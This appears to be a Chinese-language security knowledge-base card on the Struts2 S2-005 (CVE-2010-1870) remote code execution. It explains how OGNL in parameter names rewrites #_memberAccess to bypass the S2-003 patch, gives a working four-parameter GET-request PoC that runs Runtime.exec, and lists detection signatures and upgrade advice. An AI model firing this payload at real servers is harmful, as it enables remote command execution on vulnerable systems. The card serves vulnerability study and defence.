---
id: web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass
title: Struts2 S2-005：参数名 OGNL 改写 _memberAccess 的 allowStaticMethodAccess/excludeProperties，绕过 S2-003 补丁静态方法限制执行命令
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-memberaccess-static-method-sandbox-bypass
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- sandbox-bypass
- memberaccess
cve:
- CVE-2010-1870
severity: critical
confidence: high
affected_versions: Struts 2.0.0 - 2.1.8.1
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1003
  verified_at: '2026-11-22T02:06:21+08:00'
  notes: 已对照原文全文与11张配图核对；触发条件（2.0.12已含S2-003补丁仍可利用）、四参数PoC、影响版本Struts 2.0.0-2.1.8.1与原文一致；CVE-2010-1870原文未给编号，按S2-005公开对应关系标注，正确；未验证点：原文未说明allowStaticMethodAccess默认值，配图xwork-2.0.6的OgnlValueStack字段显示= true，卡中默认false一说存疑；excludeProperties为何必需原文亦未解释，均不影响PoC；未实际执行PoC
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass/
draft: false
kb_aliases:
- S2-005
- CVE-2010-1870
- Struts2-005 补丁绕过
- '#_memberAccess.allowStaticMethodAccess'
- excludeProperties EMPTY_SET
- SecurityMemberAccess 绕过
- 静态方法调用开关绕过
---

## 一句话结论

S2-003 的补丁在 `OgnlValueStack` 中新增 `allowStaticMethodAccess` 开关与 `SecurityMemberAccess` 对象来禁止静态方法调用，但这份控制对象本身以 `#_memberAccess` 暴露在 OGNL 上下文里且可写：攻击者仍通过参数名注入 OGNL，先把 `#_memberAccess.allowStaticMethodAccess` 置 true、把 `excludeProperties` 置为 `@java.util.Collections@EMPTY_SET`，再调用 `@java.lang.Runtime@getRuntime().exec(...)`，S2-003 补丁即被绕过（S2-005）。

## 原理

1. S2-003 修复后的 `OgnlValueStack` 增加了 `static boolean allowStaticMethodAccess`（默认 false）和 `securityMemberAccess` 字段；`setRoot()` 时把 `SecurityMemberAccess` 放入 context，OGNL 中以 `#_memberAccess` 引用，并在 `Ognl.setValue` 链路中据其限制静态方法调用与属性访问；
2. 这一限制的“开关”恰好是上下文里一个普通 Java 对象：OGNL 表达式可以像读写普通属性一样执行 `#_memberAccess.allowStaticMethodAccess=true`，把开关重新打开；
3. `SecurityMemberAccess` 还有 `excludeProperties` 属性（默认正则 `dojo\..*`，来自拦截器的 `excludeParams`）；原文实测还必须追加 `#_memberAccess.excludeProperties=@java.util.Collections@EMPTY_SET`（把排除集合清空），否则后续 `@java.lang.Runtime@getRuntime().exec` 不能执行成功——**该现象原文未能解释**，属于实测结论，复现时以实测为准；
4. 注入入口与 S2-003 相同：`ParametersInterceptor.setParameters()` 把参数名当作 OGNL 交给 `OgnlValueStack.setValue()`，`acceptableName()` 黑名单只拦原始字符，`#`、`=` 用 `\u0023`、`\u003d` 编码即可穿过（解码发生在 OGNL 编译阶段，晚于黑名单检查）；
5. 参数名不能含逗号，因此每条赋值单独作为一个参数名，并用 `('...')(bla)(bla)` 括号链（OGNL ASTEval）串联求值；
6. 官方最终（struts-2.2.1）的修复不再是加开关，而是用严格白名单正则 `[a-zA-Z0-9\.\]\[\(\)_\'\s]+` 校验参数名——直接让含 OGNL 语法的参数名无法通过。

## 触发条件

- Struts 2.0.0 – 2.1.8.1（原文影响区间；分析环境为 Tomcat 6.0.10 + struts-2.0.12，即**已包含 S2-003 补丁**仍可利用）；
- 存在被 `ParametersInterceptor` 处理的 Action 请求，参数名可控；
- 目标允许静态方法的 OGNL 语法（`@类@方法`），需先经 `#_memberAccess` 打开开关。

## 利用步骤

1. 参数名 1：`#context['xwork.MethodAccessor.denyMethodExecution']=false`，关闭方法执行限制；
2. 参数名 2：`#_memberAccess.allowStaticMethodAccess=true`，打开静态方法调用；
3. 参数名 3：`#_memberAccess.excludeProperties=@java.util.Collections@EMPTY_SET`，清空排除属性集合（原文实测必需）；
4. 参数名 4：`#myret=@java.lang.Runtime@getRuntime().exec('...')`，执行命令；
5. 每个参数名都包成 `('...')(bla)(bla)`，特殊字符用 `\u0023`/`\u003d` 编码；四个参数按顺序发送即可。

## PoC

原文弹计算器（GET 请求，四个参数名即 OGNL 表达式）：

```http
GET /struts2_005/login.action?('\u0023context[\'xwork.MethodAccessor.denyMethodExecution\']\u003dfalse')(bla)(bla)&('\u0023_memberAccess.allowStaticMethodAccess\u003dtrue')(bla)(bla)&('\u0023_memberAccess.excludeProperties\u003d@java.util.Collections@EMPTY_SET')(bla)(bla)&('\u0023myret\u003d@java.lang.Runtime@getRuntime().exec(\'deepin-calculator\')')(bla)(bla) HTTP/1.1
```

## 变体与关联

- S2-003 与本卡是同一入口的两代：S2-003 只需关 `denyMethodExecution`，S2-005 额外要改写 `#_memberAccess` 的两个属性（见 [[web-java-framework-struts2-s2-003-unicode-hash-param-name-ognl-rce]]）；
- 后续 OGNL 沙箱加固时代（S2-016/S2-032 之后）仍沿用“改写 `#_memberAccess`”的思路，再往后（S2-059/S2-061/S2-062）改为通过 BeanMap 或 `OgnlUtil` 清空黑名单，见 [[web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce]]、[[web-java-framework-struts2-s2-061-beanmap-ognl-rce]]；
- 未解释点：`excludeProperties` 默认 `dojo\..*` 通常不会匹配 payload，但原文实测不置空则 `Runtime.exec` 失败；复现时应以实际环境验证，勿仅凭“正则不匹配”省略该参数。

## 检测与防御

- 升级：struts-2.2.1+（参数名严格白名单版本），或迁移到受支持版本；
- 参数名白名单：部署自定义 Filter，仅允许 `[a-zA-Z0-9\.\]\[\(\)_\'\s]+` 形态的参数名；
- 检测：参数名/请求中出现 `#_memberAccess`、`allowStaticMethodAccess`、`excludeProperties`、`@java.util.Collections@EMPTY_SET`、`@java.lang.Runtime@`、`%5Cu0023`、`(bla)(bla)` 等特征；
- 运行层：最小权限运行 Web 容器，禁止派生进程；WAF 仅作补充。
